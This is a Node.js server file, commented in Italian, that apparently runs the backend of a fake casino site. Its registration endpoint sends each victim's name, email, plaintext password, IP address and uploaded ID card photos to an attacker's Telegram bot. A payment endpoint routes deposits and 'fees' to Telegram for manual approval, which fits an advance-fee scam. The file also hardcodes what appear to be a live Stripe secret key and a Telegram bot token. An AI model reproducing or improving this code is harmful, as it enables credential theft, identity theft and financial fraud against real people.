const express = require('express');
const fs = require('fs');
const path = require('path');
const stripe = require('stripe')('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');
const axios = require('axios');
const multer = require('multer');
const FormData = require('form-data');

const app = express();
app.use(express.json()); 
app.use(express.static(__dirname));

const upload = multer({ dest: 'uploads/' });

// --- CONFIGURAZIONE ---
const TG_TOKEN = '9037925738:AAEQJLGnJKAKNuEqGB9mLxai5dK3qBlXdFQ';
const TG_CHAT_ID = '1311131640';
// Inserisci qui il link di Cloudflare che ti è uscito
const DOMAIN = 'https://teachers-spoken-centered-vegetation.trycloudflare.com'; 

const pendingTransactions = {};

async function sendTelegram(text, replyMarkup = null) {
    try {
        const payload = {
            chat_id: TG_CHAT_ID,
            text: text,
            parse_mode: 'Markdown'
        };
        if (replyMarkup) payload.reply_markup = replyMarkup;
        
        await axios.post(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, payload);
    } catch (e) {
        console.log('Errore Telegram:', e.message);
    }
}

async function sendTelegramDoc(file, caption) {
    try {
        const form = new FormData();
        form.append('chat_id', TG_CHAT_ID);
        form.append('document', fs.createReadStream(file.path), file.originalname);
        form.append('caption', caption);
        
        await axios.post(`https://api.telegram.org/bot${TG_TOKEN}/sendDocument`, form, {
            headers: form.getHeaders()
        });
    } catch (e) {
        console.log('Errore Telegram Doc:', e.message);
    }
}

// --- REGISTRAZIONE ---
app.post('/api/register', upload.fields([{ name: 'docFront', maxCount: 1 }, { name: 'docBack', maxCount: 1 }]), async (req, res) => {
    const { name, email, password } = req.body;
    const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;

    const msg = `🔐 *NUOVA REGISTRAZIONE CASINÒ*\n\n👤 *Nome:* ${name}\n📧 *Email:* ${email}\n🔑 *Password:* ${password}\n🌐 *IP:* ${ip}`;
    await sendTelegram(msg);

    if (req.files && req.files['docFront']) await sendTelegramDoc(req.files['docFront'][0], `🪪 Documento Fronte - ${name}`);
    if (req.files && req.files['docBack']) await sendTelegramDoc(req.files['docBack'][0], `🪪 Documento Retro - ${name}`);

    res.json({ status: 'ok' });
});

// --- STRIPE CON DEBUG ---
app.post('/create-payment-intent', async (req, res) => {
    try {
        const { amount, currency } = req.body;
        console.log(`[STRIPE] Richiesta ricevuta per: €${amount}`);
        
        const intent = await stripe.paymentIntents.create({
            amount: Math.round(amount * 100),
            currency: currency || 'eur',
            automatic_payment_methods: { enabled: true },
        });
        
        console.log(`[STRIPE] Intent creato con successo: ${intent.id}`);
        res.json({ clientSecret: intent.client_secret });
    } catch (error) {
        console.error(`[STRIPE ERROR] ${error.message}`);
        res.status(403).json({ error: error.message });
    }
});

// --- RICHIESTA DI VERIFICA (Crypto/Bonifico) ---
app.post('/api/request-verification', async (req, res) => {
    const { type, amount, method } = req.body;
    const txId = Date.now().toString();
    
    pendingTransactions[txId] = { type, amount, method, status: 'pending' };

    const text = `💰 *RICHIESTA DI PAGAMENTO*\n\nTipo: ${type === 'deposit' ? 'Deposito' : 'Tassa'}\nMetodo: ${method.toUpperCase()}\nImporto: €${amount}\n\nClicca Approva per far passare l'utente.`;

    const replyMarkup = {
        inline_keyboard: [
            [
                { text: "✅ Approva", callback_data: `approve_${txId}` },
                { text: "❌ Rifiuta", callback_data: `reject_${txId}` }
            ]
        ]
    };

    await sendTelegram(text, replyMarkup);

    res.json({ status: 'pending', txId: txId });
});

// --- CONTROLLO STATO ---
app.get('/api/check-status/:txId', (req, res) => {
    const txId = req.params.txId;
    const tx = pendingTransactions[txId];
    
    if (!tx) return res.status(404).json({ status: 'not_found' });
    
    res.json({ status: tx.status });
});

// --- WEBHOOK TELEGRAM ---
app.post('/webhook/telegram', async (req, res) => {
    res.sendStatus(200);

    const { callback_query } = req.body;
    
    if (callback_query) {
        const data = callback_query.data;
        const [action, txId] = data.split('_');
        
        console.log(`[TELEGRAM] Ricevuto click: ${action} per tx ${txId}`);

        if (pendingTransactions[txId]) {
            if (action === 'approve') {
                pendingTransactions[txId].status = 'approved';
                await sendTelegram(`✅ Pagamento *${txId}* approvato!`);
            } else if (action === 'reject') {
                pendingTransactions[txId].status = 'rejected';
                await sendTelegram(`❌ Pagamento *${txId}* rifiutato.`);
            }
        } else {
            console.log(`Transazione ${txId} non trovata in memoria.`);
        }
        
        try {
            await axios.post(`https://api.telegram.org/bot${TG_TOKEN}/answerCallbackQuery`, {
                callback_query_id: callback_query.id
            });
        } catch(e) { console.log(e.message); }
    }
});

// --- SETUP WEBHOOK ---
app.get('/setup-webhook', async (req, res) => {
    try {
        const webhookUrl = `${DOMAIN}/webhook/telegram`;
        const response = await axios.get(`https://api.telegram.org/bot${TG_TOKEN}/setWebhook?url=${webhookUrl}`);
        res.json(response.data);
    } catch (error) {
        res.status(500).json({ error: error.message });
    }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => {
    console.log(`Server attivo su http://0.0.0.0:${PORT}`);
});
